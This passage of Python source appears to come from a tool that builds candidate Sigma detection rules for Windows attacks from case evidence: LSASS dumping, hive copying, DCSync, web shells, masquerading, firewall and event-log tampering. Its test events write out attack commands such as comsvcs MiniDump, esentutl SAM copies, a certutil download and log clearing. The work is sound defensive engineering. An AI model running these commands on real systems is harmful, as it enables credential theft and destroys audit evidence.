        "positive": ("wevtutil.exe", "wevtutil.exe clear-log Security"),
        "negatives": [("Querying a log", "wevtutil.exe", "wevtutil qe Security /c:5"),
                      ("Listing logs", "wevtutil.exe", "wevtutil el"),
                      ("Another program with the same words", "logtool.exe", "logtool.exe cl Security")],
    },
    # ---- endpoint-attack-v4 findings (2026-12-07)
    "EP-T1135-NET-VIEW-OR-SHARE": {
        "exes": ("net.exe", "net1.exe"),
        "title": "Net Listing Network Shares",
        "description": "Candidate from case evidence: net.exe listed the computers or shares on the network (net view, or net share "
                       "without creating or deleting a share), a common step when an intruder looks for data to reach. Not covered: "
                       "the same lookup through PowerShell, WMI or another tool.",
        "selections": {"selection_view": {"CommandLine|contains": " view"},
                       "selection_share": {"CommandLine|contains": " share"},
                       "filter_change": {"CommandLine|contains": ["=", " /delete"]}},
        "condition": "selection_image and (selection_view or (selection_share and not filter_change))",
        "falsepositives": ["Administrators and helpdesk staff listing shares", "Logon scripts that enumerate shares",
                           "A command line that contains a word starting with view or share"],
        "behaviour": "share_discovery",
        "positive": ("net1.exe", "net1 share"),
        "negatives": [("Creating a share", "net.exe", "net share Data=C:\\Data /grant:everyone,full"),
                      ("Listing local users", "net.exe", "net user"),
                      ("Another program with the same word", "netscan.exe", "netscan.exe view")],
    },
    "EP-T1562.004-FIREWALL-OPEN-OR-OFF": {
        "exes": ("netsh.exe", "powershell.exe", "pwsh.exe"),
        "own_images": True,
        "title": "Firewall Rule Added or Firewall Turned Off",
        "description": "Candidate from case evidence: netsh added a firewall allow rule, program or port, or turned a firewall profile "
                       "off, or PowerShell disabled a firewall profile, which opens the host to inbound connections. Not covered: "
                       "extra spaces inside the netsh words, New-NetFirewallRule, and changes through Group Policy or the registry.",
        "selections": {"selection_netsh": {"Image|endswith": "\\netsh.exe"},
                       "selection_add": {"CommandLine|contains": ["firewall add rule", "firewall add allowedprogram", "firewall add portopening"]},
                       "selection_opmode": {"CommandLine|contains": ["firewall set opmode disable", "firewall set opmode mode=disable"]},
                       "selection_advfw": {"CommandLine|contains": "advfirewall set "},
                       "selection_off": {"CommandLine|contains": " state off"},
                       "selection_ps": {"Image|endswith": ["\\powershell.exe", "\\pwsh.exe"]},
                       "selection_cmdlet": {"CommandLine|contains": "set-netfirewallprofile"},
                       "selection_disabled": {"CommandLine|contains": ["-enabled false", "-enabled $false", "-enabled 0"]}},
        "condition": "(selection_netsh and (selection_add or selection_opmode or (selection_advfw and selection_off))) or "
                     "(selection_ps and selection_cmdlet and selection_disabled)",
        "falsepositives": ["Installers adding a firewall rule for their own program", "Administrators changing the firewall during maintenance"],
        "behaviour": "firewall_tampering",
        "positive": ("powershell.exe", "powershell -c Set-NetFirewallProfile -Profile Domain,Public -Enabled False"),
        "negatives": [("Showing the firewall state", "netsh.exe", "netsh advfirewall show allprofiles"),
                      ("Turning the firewall on", "netsh.exe", "netsh advfirewall set allprofiles state on"),
                      ("Another program with the same words", "fwtool.exe", "fwtool.exe advfirewall firewall add rule name=x")],
    },
    "EP-T1003.002-HIVE-FILE-COPY": {
        "exes": None,  # any program: the shadow-copy form is usually a shell's copy command
        "own_images": True,
        "title": "Registry Hive File Copied from a Shadow Copy or with Esentutl",
        "description": "Candidate from case evidence: a command named the SAM, SECURITY or SYSTEM hive file inside a volume shadow "
                       "copy, or esentutl copied a hive file, which gets around the lock Windows holds on the live hives so the "
                       "password hashes can be read offline. Not covered: forward slashes in the path, reg save (a separate finding) "
                       "and copies made through backup software APIs.",
        "selections": {"selection_hive": {"CommandLine|contains": ["\\config\\sam", "\\config\\security", "\\config\\system"]},
                       "selection_shadow": {"CommandLine|contains": "HarddiskVolumeShadowCopy"},
                       "selection_esentutl": {"Image|endswith": "\\esentutl.exe"},
                       "selection_copy": {"CommandLine|contains": ["/y ", "-y "]},
                       "filter_profile": {"CommandLine|contains": "\\config\\systemprofile"}},
        "condition": "selection_hive and (selection_shadow or (selection_esentutl and selection_copy)) and not filter_profile",
        "falsepositives": ["Backup or forensic tools that copy hive files from a shadow copy"],
        "behaviour": "credential_dumping",
        "positive": ("esentutl.exe", "esentutl.exe /y /vss C:\\Windows\\System32\\config\\SAM /d C:\\Temp\\s.bak"),
        "negatives": [("Listing shadow copies", "vssadmin.exe", "vssadmin list shadows"),
                      ("Esentutl repairing a database", "esentutl.exe", "esentutl /p C:\\Data\\app.edb"),
                      ("The system profile folder inside a shadow copy", "cmd.exe",
                       "cmd /c dir \\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy1\\Windows\\System32\\config\\systemprofile")],
    },
}


def _command_line_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                            events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    spec = _CMD_SPECS[mapping.rule_id]
    keys = set(mapping.evidence_keys)
    exes = spec["exes"]
    hits = [e for e in events if e.event_key in keys and e.command_line and (exes is None or str(e.process_name or "").lower() in exes)]
    if not hits:
        # A finding carried only by a Windows Security event (for example 1102, log cleared) is a different log source.
        if any(e.event_key in keys and e.source_type == "windows_security" and e.source_event_id != "4688" for e in events):
            return None, "LOGSOURCE_NOT_CATALOGUED"
        return None, "NO_TEMPLATE"
    names = list(spec["selections"])
    rule = _rule(
        case_id, mapping, title=spec["title"], description=spec["description"] + " Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={**({} if spec.get("own_images") else {"selection_image": {"Image|endswith": ["\\" + x for x in spec["exes"]]}}),
                   **spec["selections"],
                   "condition": spec.get("condition") or " and ".join(["selection_image"] + names)},
        falsepositives=list(spec["falsepositives"]),
    )
    ev = next((e for e in hits if rule_matches(rule, {"Image": SYS32 + str(e.process_name or ""), "CommandLine": str(e.command_line)})), None)
    if ev is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    exe, cmd = spec["positive"]
    tests = [{"name": "Observed in this case (command line from the record)", "kind": "positive", "from_evidence": True,
              "event": {"Image": SYS32 + str(ev.process_name or ""), "CommandLine": str(ev.command_line)}},
             {"name": "Another form of the same behaviour", "kind": "positive", "from_evidence": False,
              "event": {"Image": SYS32 + exe, "CommandLine": cmd}}]
    tests += [{"name": n, "kind": "negative", "from_evidence": False,
               "event": {"Image": (SYS32 if exes is None or x.lower() in exes else "C:\\Program Files\\Vendor\\") + x, "CommandLine": c}}
              for n, x, c in spec["negatives"]]
    victim = [str(ev.host or "").lower(), str(ev.user or "").lower(), str(ev.command_line or "").lower()]
    return {"rule": rule, "tests": tests, "behaviour": spec["behaviour"], "indicator": False, "evidence": [ev], "victim_values": victim}, None


def _lsass_dump_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                          events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """The three command forms EP-T1003.001-DUMP-COMMAND recognises, as one rule. Shows the command, not a successful dump."""
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and e.command_line]
    if not hits:
        return None, "NO_TEMPLATE"
    rule = _rule(
        case_id, mapping,
        title="Command to Dump LSASS Memory",
        description="Candidate from case evidence: a command that dumps the memory of lsass.exe, where Windows keeps logon "
                    "credentials: procdump aimed at lsass, rundll32 calling comsvcs MiniDump, or the mimikatz sekurlsa syntax. "
                    "It shows the command was run, not that a dump succeeded. Not covered: renamed tools, lsass named only "
                    "by its process id in a procdump command, and the comsvcs export called by ordinal (#24). Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={
            "selection_procdump": {"Image|endswith": ["\\procdump.exe", "\\procdump64.exe"], "CommandLine|contains": "lsass"},
            "selection_rundll32": {"Image|endswith": "\\rundll32.exe"},
            "selection_comsvcs": {"CommandLine|contains": "comsvcs"},
            "selection_minidump": {"CommandLine|contains": "minidump"},
            "selection_sekurlsa": {"CommandLine|contains": "sekurlsa::"},
            "condition": "selection_procdump or (selection_rundll32 and selection_comsvcs and selection_minidump) or selection_sekurlsa",
        },
        falsepositives=["Administrators or support staff capturing an lsass dump for a crash investigation"],
    )
    ev = next((e for e in hits if rule_matches(rule, {"Image": SYS32 + str(e.process_name or ""), "CommandLine": str(e.command_line)})), None)
    if ev is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    tests = [
        {"name": "Observed in this case (command line from the record)", "kind": "positive", "from_evidence": True,
         "event": {"Image": SYS32 + str(ev.process_name or ""), "CommandLine": str(ev.command_line)}},
        {"name": "The comsvcs MiniDump form", "kind": "positive", "from_evidence": False,
         "event": {"Image": SYS32 + "rundll32.exe", "CommandLine": "rundll32.exe C:\\Windows\\System32\\comsvcs.dll, MiniDump 624 C:\\Temp\\out.dmp full"}},
        {"name": "Procdump capturing a web server process", "kind": "negative", "from_evidence": False,
         "event": {"Image": "C:\\Tools\\procdump64.exe", "CommandLine": "procdump64.exe -ma w3wp.exe C:\\Dumps\\w3wp.dmp"}},
        {"name": "Rundll32 loading comsvcs for something else", "kind": "negative", "from_evidence": False,
         "event": {"Image": SYS32 + "rundll32.exe", "CommandLine": "rundll32.exe comsvcs.dll,DllRegisterServer"}},
        {"name": "An editor opening a document about lsass", "kind": "negative", "from_evidence": False,
         "event": {"Image": SYS32 + "notepad.exe", "CommandLine": "notepad.exe C:\\Notes\\lsass-hardening.txt"}},
    ]
    victim = [str(ev.host or "").lower(), str(ev.user or "").lower(), str(ev.command_line or "").lower()]
    return {"rule": rule, "tests": tests, "behaviour": "credential_dumping", "indicator": False, "evidence": [ev], "victim_values": victim}, None


# ---- endpoint-attack-v4 templates (2026-12-07, docs/10_Research/Sigma_Coverage_2026-12-07.md). Every rule value below is a fixed
# constant; evidence values appear only in the observed-case test event and in the victim-value check, never in the rule.

def _victim(ev: Any, *extra: str) -> list[str]:
    return [str(ev.host or "").lower(), str(ev.user or "").lower(), str(ev.command_line or "").lower()] + [x.lower() for x in extra if x]


def _built(rule: dict[str, Any], tests: list[dict[str, Any]], behaviour: str, ev: Any, victim: list[str]) -> dict[str, Any]:
    return {"rule": rule, "tests": tests, "behaviour": behaviour, "indicator": False, "evidence": [ev], "victim_values": victim}


def _certutil_in_command_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                                   events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """A shell or script command line that itself runs certutil with a URL switch. The URL stays out of the rule."""
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and e.command_line]
    if not hits:
        return None, "NO_TEMPLATE"
    # certutil.exe's own record already gets the narrower process rule (EP-T1105-CERTUTIL-DOWNLOAD); do not offer a second, broader one.
    others = [e for e in hits if str(e.process_name or "").lower() != "certutil.exe"]
    if not others:
        return None, "COVERED_BY_ANOTHER_RULE"
    rule = _rule(
        case_id, mapping,
        title="Command Line Running Certutil to Fetch a URL",
        description="Candidate from case evidence: a command line (for example cmd /c or a script host) invoked certutil with its "
                    "URL-cache or CTL-verification switch and an http or https address, a known way to download tools with a signed "
                    "system binary. Not covered: certutil renamed, the switch built at run time, FTP or network-share sources. "
                    "Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={
            "selection_tool": {"CommandLine|contains": "certutil"},
            "selection_switch": {"CommandLine|contains": ["-urlcache", "/urlcache", "-verifyctl", "/verifyctl"]},
            "selection_url": {"CommandLine|contains": ["http://", "https://"]},
            "condition": "selection_tool and selection_switch and selection_url",
        },
        falsepositives=["Administrators testing certificate revocation or CRL download from a script",
                        "A command line that only mentions certutil in a file name next to these words"],
    )
    ev = next((e for e in others if rule_matches(rule, {"Image": SYS32 + str(e.process_name or ""), "CommandLine": str(e.command_line)})), None)
    if ev is None:
        return None, "NO_WEB_ADDRESS"
    tests = [
        {"name": "Observed in this case (command line from the record)", "kind": "positive", "from_evidence": True,
         "event": {"Image": SYS32 + str(ev.process_name or ""), "CommandLine": str(ev.command_line)}},
        {"name": "A script host running the same command", "kind": "positive", "from_evidence": False,
         "event": {"Image": SYS32 + "wscript.exe", "CommandLine": "cmd.exe /c certutil.exe -urlcache -f https://files.example.net/a.bin a.bin"}},
        {"name": "Clearing the URL cache from a shell, no address", "kind": "negative", "from_evidence": False,
         "event": {"Image": SYS32 + "cmd.exe", "CommandLine": "cmd /c certutil -urlcache * delete"}},
        {"name": "Another download tool in a shell", "kind": "negative", "from_evidence": False,
         "event": {"Image": SYS32 + "cmd.exe", "CommandLine": "cmd /c curl.exe -o a.bin https://files.example.net/a.bin"}},
        {"name": "Certutil verifying a local certificate", "kind": "negative", "from_evidence": False,
         "event": {"Image": SYS32 + "cmd.exe", "CommandLine": "cmd /c certutil -verify C:\\certs\\server.cer"}},
    ]
    return _built(rule, tests, "signed_binary_download", ev, _victim(ev)), None


def _lsass_dump_file_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                               events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """File creation (Sysmon 11) of an lsass*.dmp file by a process other than Windows Error Reporting."""
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and _source_field(e, "TargetFilename")]
    if not hits:
        return None, "NO_TEMPLATE"
    rule = _rule(
        case_id, mapping,
        title="LSASS Memory Dump File Written",
        description="Candidate from case evidence: a file whose name starts with lsass and ends in .dmp was created by a program "
                    "other than Windows Error Reporting, the usual result of dumping LSASS memory to steal logon credentials. "
                    "Not covered: a dump given another name, and dumps written straight to the network. Requires analyst review.",
        logsource={"category": "file_event", "product": "windows"},
        detection={
            "selection": {"TargetFilename|contains": "\\lsass", "TargetFilename|endswith": ".dmp"},
            "filter_wer": {"Image|endswith": "\\WerFault.exe"},
            "condition": "selection and not filter_wer",
        },
        falsepositives=["Support engineers capturing an LSASS dump for a crash investigation",
                        "A folder whose name starts with lsass holding unrelated .dmp files"],
    )
    image_of = lambda e: _source_field(e, "Image") or SYS32 + str(e.process_name or "")
    ev = next((e for e in hits if rule_matches(rule, {"TargetFilename": _source_field(e, "TargetFilename"), "Image": image_of(e)})), None)
    if ev is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    target = _source_field(ev, "TargetFilename")
    tests = [
        {"name": "Observed in this case (file name and program from the record)", "kind": "positive", "from_evidence": True,
         "event": {"TargetFilename": target, "Image": image_of(ev)}},
        {"name": "Another program writing a dump to Temp", "kind": "positive", "from_evidence": False,
         "event": {"TargetFilename": "C:\\Windows\\Temp\\lsass_0412.dmp", "Image": "C:\\Users\\Public\\tool.exe"}},
        {"name": "Windows Error Reporting writing a crash dump", "kind": "negative", "from_evidence": False,
         "event": {"TargetFilename": "C:\\ProgramData\\Microsoft\\Windows\\WER\\Temp\\lsass.exe.dmp", "Image": SYS32 + "WerFault.exe"}},
        {"name": "Dump of another process", "kind": "negative", "from_evidence": False,
         "event": {"TargetFilename": "C:\\Dumps\\w3wp.dmp", "Image": "C:\\Tools\\procdump64.exe"}},
        {"name": "File whose name only contains lsass", "kind": "negative", "from_evidence": False,
         "event": {"TargetFilename": "C:\\Temp\\notlsass.dmp", "Image": "C:\\Tools\\tool.exe"}},
    ]
    return _built(rule, tests, "credential_dumping", ev, _victim(ev, target, image_of(ev))), None


# Core Windows process names EP-T1036.005 judges (correlation/mitre_endpoint.py _CORE_PROCESS_NAMES); a unit test keeps the two in step.
CORE_PROCESS_SHOWN = ("\\svchost.exe", "\\lsass.exe", "\\csrss.exe", "\\services.exe", "\\smss.exe", "\\wininit.exe", "\\winlogon.exe",
                      "\\spoolsv.exe", "\\taskhostw.exe")
_LEADING_EXE = re.compile(r"^\s*\"?([a-z]:\\[^\"]*?\.exe)(?=[\s\"]|$)", re.IGNORECASE)  # the same reading as the mapping rule


def _masquerade_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                          events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """A core Windows process name started from outside the Windows directory. Name list and folder only."""
    keys = set(mapping.evidence_keys)

    def path_of(e: Any) -> str:
        path = _source_field(e, "NewProcessName")
        if not path:
            m = _LEADING_EXE.match(str(e.command_line or ""))
            path = m.group(1) if m else ""
        return path.replace("/", "\\")

    hits = [e for e in events if e.event_key in keys and path_of(e)]
    if not hits:
        return None, "NO_TEMPLATE"
    rule = _rule(
        case_id, mapping,
        title="Core Windows Process Name Running Outside the Windows Folder",
        description="Candidate from case evidence: a program named like a core Windows process (svchost, lsass, csrss, services, "
                    "smss, wininit, winlogon, spoolsv, taskhostw) ran from outside the Windows folder, so it is a different file "
                    "hiding behind a trusted name. Not covered: look-alike names (scvhost.exe), and a copy placed inside the Windows "
                    "folder. Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={
            "selection": {"Image|endswith": list(CORE_PROCESS_SHOWN)},
            "filter_windows": {"Image|contains": ":\\Windows\\"},
            "condition": "selection and not filter_windows",
        },
        falsepositives=["Sandboxes, virtualisation or backup software that run copies of system files from another folder"],
    )
    ev = next((e for e in hits if rule_matches(rule, {"Image": path_of(e)})), None)
    if ev is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    tests = [
        {"name": "Observed in this case (path from the record)", "kind": "positive", "from_evidence": True, "event": {"Image": path_of(ev)}},
        {"name": "Another core name in a user folder", "kind": "positive", "from_evidence": False,
         "event": {"Image": "C:\\Users\\Public\\lsass.exe"}},
        {"name": "The real svchost", "kind": "negative", "from_evidence": False, "event": {"Image": SYS32 + "svchost.exe"}},
        {"name": "Name that only ends like svchost", "kind": "negative", "from_evidence": False,
         "event": {"Image": "C:\\Tools\\notsvchost.exe"}},
        {"name": "An ordinary program outside Windows", "kind": "negative", "from_evidence": False,
         "event": {"Image": "C:\\Program Files\\Vendor\\agent.exe"}},
    ]
    return _built(rule, tests, "masquerading", ev, _victim(ev, path_of(ev))), None


# Web server workers EP-T1505.003 matches (correlation/mitre_endpoint.py); the children are the same interpreters as the WMI rule.
WEB_PARENTS_SHOWN = ("\\w3wp.exe", "\\httpd.exe", "\\nginx.exe", "\\php-cgi.exe", "\\UMWorkerProcess.exe")


def _web_shell_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                         events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """Process lineage: a web server worker started a command interpreter. Parent and child image only."""
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and e.process_name and _source_field(e, "ParentImage")]
    if not hits:
        return None, "NO_TEMPLATE"
    rule = _rule(
        case_id, mapping,
        title="Web Server Worker Starting a Command Interpreter",
        description="Candidate from case evidence: a web server worker (IIS w3wp, Apache httpd, nginx, php-cgi, Exchange "
                    "UMWorkerProcess) started a command shell or script host, which is how a web shell runs commands. Not covered: "
                    "other web servers or application servers (Tomcat, Node), and a renamed interpreter. Requires analyst review.",
        logsource={"category": "process_creation", "product": "windows"},
        detection={
            "selection_parent": {"ParentImage|endswith": list(WEB_PARENTS_SHOWN)},
            "selection_child": {"Image|endswith": list(WMI_CHILDREN)},
            "condition": "selection_parent and selection_child",
        },
        falsepositives=["Web applications that legitimately shell out to a script or command"],
    )
    ev = next((e for e in hits if rule_matches(rule, {"ParentImage": _source_field(e, "ParentImage"), "Image": SYS32 + str(e.process_name)})), None)
    if ev is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    child = str(ev.process_name)
    tests = [
        {"name": "Observed in this case (parent and process name from the record)", "kind": "positive", "from_evidence": True,
         "event": {"ParentImage": _source_field(ev, "ParentImage"), "Image": SYS32 + child}},
        {"name": "Apache starting PowerShell", "kind": "positive", "from_evidence": False,
         "event": {"ParentImage": "C:\\Apache24\\bin\\httpd.exe", "Image": SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"}},
        {"name": "IIS starting its own compiler", "kind": "negative", "from_evidence": False,
         "event": {"ParentImage": SYS32 + "inetsrv\\w3wp.exe", "Image": "C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe"}},
        {"name": "The same interpreter started from Explorer", "kind": "negative", "from_evidence": False,
         "event": {"ParentImage": "C:\\Windows\\explorer.exe", "Image": SYS32 + child}},
        {"name": "Parent whose name only ends like w3wp", "kind": "negative", "from_evidence": False,
         "event": {"ParentImage": "C:\\Tools\\notw3wp.exe", "Image": SYS32 + child}},
    ]
    return _built(rule, tests, "process_lineage", ev, _victim(ev)), None


# Windows Security log findings (service security). The account name stays out of the rule; only "not a computer account" is used.
_DCSYNC_RIGHTS = ("1131f6aa-9c07-11d1-f79f-00c04fc2dcd2", "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2", "89e95b76-444d-4c62-991a-0facbeda640c")
_SEC_SPECS: dict[str, dict[str, Any]] = {
    "EP-T1003.006-DCSYNC-REPLICATION-RIGHT": {
        "event_ids": ("4662",),
        "title": "Directory Replication Right Used by a User Account (DCSync)",
        "description": "Candidate from case evidence: Windows Security event 4662 shows a directory-replication right "
                       "(Get-Changes, Get-Changes-All or Get-Changes-In-Filtered-Set) used by an account that is not a computer "
                       "account, which is how DCSync copies password hashes from a domain controller. Needs Directory Service Access "
                       "auditing on domain controllers. Not covered: an attacker acting as a domain controller's own computer account.",
        "selection": {"EventID": "4662", "Properties|contains": list(_DCSYNC_RIGHTS)},
        "falsepositives": ["Directory synchronisation service accounts (for example Entra Connect) that replicate legitimately"],
        "behaviour": "credential_dumping",
        "positive": {"EventID": "4662", "Properties": "%%7688 {1131f6ad-9c07-11d1-f79f-00c04fc2dcd2}", "SubjectUserName": "LAB\\mallory"},
        "negatives": [("The same right used by a domain controller", {"EventID": "4662", "SubjectUserName": "DC02$",
                                                                       "Properties": "%%7688 {1131f6aa-9c07-11d1-f79f-00c04fc2dcd2}"}),
                      ("Ordinary directory read", {"EventID": "4662", "SubjectUserName": "LAB\\alice",
                                                   "Properties": "%%7684 {bf967aba-0de6-11d0-a285-00aa003049e2}"}),
                      ("Another event with the same text", {"EventID": "4624", "SubjectUserName": "LAB\\alice",
                                                            "Properties": "1131f6ad-9c07-11d1-f79f-00c04fc2dcd2"})],
    },
    "EP-T1053.005-TASK-REGISTERED-EVENT": {
        "event_ids": ("4698", "4702"),
        "title": "Scheduled Task Created or Changed by a User Account",
        "description": "Candidate from case evidence: Windows Security event 4698 (task created) or 4702 (task updated) by an "
                       "account that is not a computer account, which also records tasks created remotely. Needs Other Object Access "
                       "auditing. The task's action is not judged. Not covered: changes made as SYSTEM or another computer account.",
        "selection": {"EventID": ["4698", "4702"]},
        "falsepositives": ["Installers and per-user updaters that create tasks under the user's account",
                           "Administrators creating maintenance tasks"],
        "behaviour": "scheduled_task_persistence",
        "positive": {"EventID": "4702", "SubjectUserName": "LAB\\dave", "TaskName": "\\Updater"},
        "negatives": [("Windows maintaining its own task", {"EventID": "4698", "SubjectUserName": "WS01$", "TaskName": "\\Microsoft\\Windows\\Defrag"}),
                      ("A logon by the same user", {"EventID": "4624", "SubjectUserName": "LAB\\dave"}),
                      ("Task deleted, not created", {"EventID": "4699", "SubjectUserName": "LAB\\dave", "TaskName": "\\Updater"})],
    },
}


def _security_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                        events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    spec = _SEC_SPECS[mapping.rule_id]
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and e.source_type == "windows_security"
            and e.source_event_id in spec["event_ids"] and e.user]
    if not hits:
        return None, "NO_TEMPLATE"
    rule = _rule(
        case_id, mapping, title=spec["title"], description=spec["description"] + " Requires analyst review.",
        logsource={"product": "windows", "service": "security"},
        detection={"selection": spec["selection"], "filter_computer": {"SubjectUserName|endswith": "$"},
                   "condition": "selection and not filter_computer"},
        falsepositives=list(spec["falsepositives"]),
    )
    fields_of = lambda e: {k: v for k, v in (("EventID", e.source_event_id), ("SubjectUserName", str(e.user)),
                                             ("Properties", _source_field(e, "Properties")), ("TaskName", _source_field(e, "TaskName"))) if v}
    ev = next((e for e in hits if rule_matches(rule, fields_of(e))), None)
    if ev is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    tests = [{"name": "Observed in this case (event from the record)", "kind": "positive", "from_evidence": True, "event": fields_of(ev)},
             {"name": "Another form of the same behaviour", "kind": "positive", "from_evidence": False, "event": dict(spec["positive"])}]
    tests += [{"name": n, "kind": "negative", "from_evidence": False, "event": dict(f)} for n, f in spec["negatives"]]
    return _built(rule, tests, spec["behaviour"], ev, _victim(ev, _source_field(ev, "TaskName"))), None


_EVENTLOG_DESCRIPTION = ("Candidate from case evidence: the event log was switched off or redirected through the registry (the EventLog "
                         "service start type set to disabled, a log's File path changed, or the MiniNt key created, which makes Windows "
                         "stop writing the event log). ")


def _eventlog_registry_candidate(case_id: str, mapping: Any, evidence: list[Any], incident_obs: list[Any],
                                 events: tuple[Any, ...] = ()) -> tuple[Optional[dict[str, Any]], Any]:
    """Three evidence forms, one rule each: Sysmon 13 value set, Sysmon 12 MiniNt key created, or a reg.exe add command."""
    keys = set(mapping.evidence_keys)
    hits = [e for e in events if e.event_key in keys and (_source_field(e, "TargetObject") or e.command_line)]
    if not hits:
        return None, "NO_TEMPLATE"
    common = dict(falsepositives=["Administrators moving a log file to another disk", "Imaging or recovery tooling (Windows PE uses MiniNt)"])
    forms = {
        "set": _rule(case_id, mapping, title="Event Log Disabled or Redirected in the Registry",
                     description=_EVENTLOG_DESCRIPTION + "This rule covers the value changes. Not covered: the MiniNt key (a key "
                                 "creation, separate rule) and the same change through PowerShell remoting without Sysmon. Requires analyst review.",
                     logsource={"category": "registry_set", "product": "windows"},
                     detection={"selection_start": {"TargetObject|endswith": "\\Services\\EventLog\\Start", "Details|contains": "0x00000004"},
                                "selection_file": {"TargetObject|contains": "\\Services\\EventLog\\", "TargetObject|endswith": "\\File"},
                                "condition": "selection_start or selection_file"}, **common),
        "add": _rule(case_id, mapping, title="MiniNt Registry Key Created",
                     description=_EVENTLOG_DESCRIPTION + "This rule covers the MiniNt key creation only. Requires analyst review.",
                     logsource={"category": "registry_add", "product": "windows"},
                     detection={"selection": {"TargetObject|endswith": "\\Control\\MiniNt", "EventType": "CreateKey"},
                                "condition": "selection"}, **common),
        "cmd": _rule(case_id, mapping, title="Reg.exe Disabling or Redirecting the Event Log",
                     description=_EVENTLOG_DESCRIPTION + "This rule covers reg.exe add commands. Not covered: quotes around the value "
                                 "name, extra spaces, and the same change through PowerShell or regedit. Requires analyst review.",
                     logsource={"category": "process_creation", "product": "windows"},
                     detection={"selection_image": {"Image|endswith": "\\reg.exe"},
                                "selection_add": {"CommandLine|contains": " add "},
                                "selection_minint": {"CommandLine|contains": "\\Control\\MiniNt"},
                                "selection_eventlog": {"CommandLine|contains": "\\Services\\EventLog"},
                                "selection_file": {"CommandLine|contains": "/v file"},
                                "selection_start": {"CommandLine|contains": "/v start"},
                                "selection_disabled": {"CommandLine|contains": ["/d 4", "/d 0x4", "/d 0x00000004"]},
                                "condition": "selection_image and selection_add and (selection_minint or (selection_eventlog and "
                                             "(selection_file or (selection_start and selection_disabled))))"}, **common),
    }

    def form_of(e: Any) -> tuple[str, dict[str, str]]:
        if e.source_type == "sysmon" and e.source_event_id in ("12", "13"):
            fields = {k: _source_field(e, k) for k in ("TargetObject", "Details", "EventType", "Image") if _source_field(e, k)}
            return ("add" if e.source_event_id == "12" else "set"), fields
        return "cmd", {"Image": SYS32 + str(e.process_name or ""), "CommandLine": str(e.command_line or "")}

    chosen = next(((f, fields, e) for e in hits for f, fields in [form_of(e)] if rule_matches(forms[f], fields)), None)
    if chosen is None:
        return None, "OBSERVED_FORM_NOT_COVERED"
    form, fields, ev = chosen
    other = {
        "set": [("Same form, another log", "positive", {"TargetObject": "HKLM\\System\\CurrentControlSet\\Services\\EventLog\\System\\File",
                                                        "Details": "C:\\x\\sys.evtx", "Image": SYS32 + "reg.exe"}),
                ("EventLog start type set to automatic", "negative", {"TargetObject": "HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Start",
                                                                      "Details": "DWORD (0x00000002)", "Image": SYS32 + "services.exe"}),
                ("Log size changed", "negative", {"TargetObject": "HKLM\\System\\CurrentControlSet\\Services\\EventLog\\Security\\MaxSize",
                                                  "Details": "DWORD (0x01400000)", "Image": SYS32 + "svchost.exe"}),
                ("Unrelated service start type", "negative", {"TargetObject": "HKLM\\System\\CurrentControlSet\\Services\\Spooler\\Start",
                                                              "Details": "DWORD (0x00000004)", "Image": SYS32 + "services.exe"})],
        "add": [("Same key under another control set", "positive", {"TargetObject": "HKLM\\System\\ControlSet001\\Control\\MiniNt",
                                                                     "EventType": "CreateKey", "Image": SYS32 + "reg.exe"}),
                ("The MiniNt key deleted", "negative", {"TargetObject": "HKLM\\System\\CurrentControlSet\\Control\\MiniNt",
                                                        "EventType": "DeleteKey", "Image": SYS32 + "reg.exe"}),
                ("Another control key created", "negative", {"TargetObject": "HKLM\\System\\CurrentControlSet\\Control\\Session Manager",
                                                             "EventType": "CreateKey", "Image": SYS32 + "svchost.exe"}),
                ("Key whose name only ends like MiniNt", "negative", {"TargetObject": "HKLM\\Software\\Vendor\\NotMiniNt",
                                                                      "EventType": "CreateKey", "Image": SYS32 + "reg.exe"})],
        "cmd": [("The start-type form", "positive", {"Image": SYS32 + "reg.exe", "CommandLine":
                                                     "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\EventLog /v Start /t REG_DWORD /d 4 /f"}),
                ("Reading the EventLog key", "negative", {"Image": SYS32 + "reg.exe", "CommandLine":
                                                          "reg query HKLM\\SYSTEM\\CurrentControlSet\\Services\\EventLog\\Security"}),
                ("Setting the start type to automatic", "negative", {"Image": SYS32 + "reg.exe", "CommandLine":
                                                                     "reg add HKLM\\SYSTEM\\CurrentControlSet\\Services\\EventLog /v Start /t REG_DWORD /d 2 /f"}),
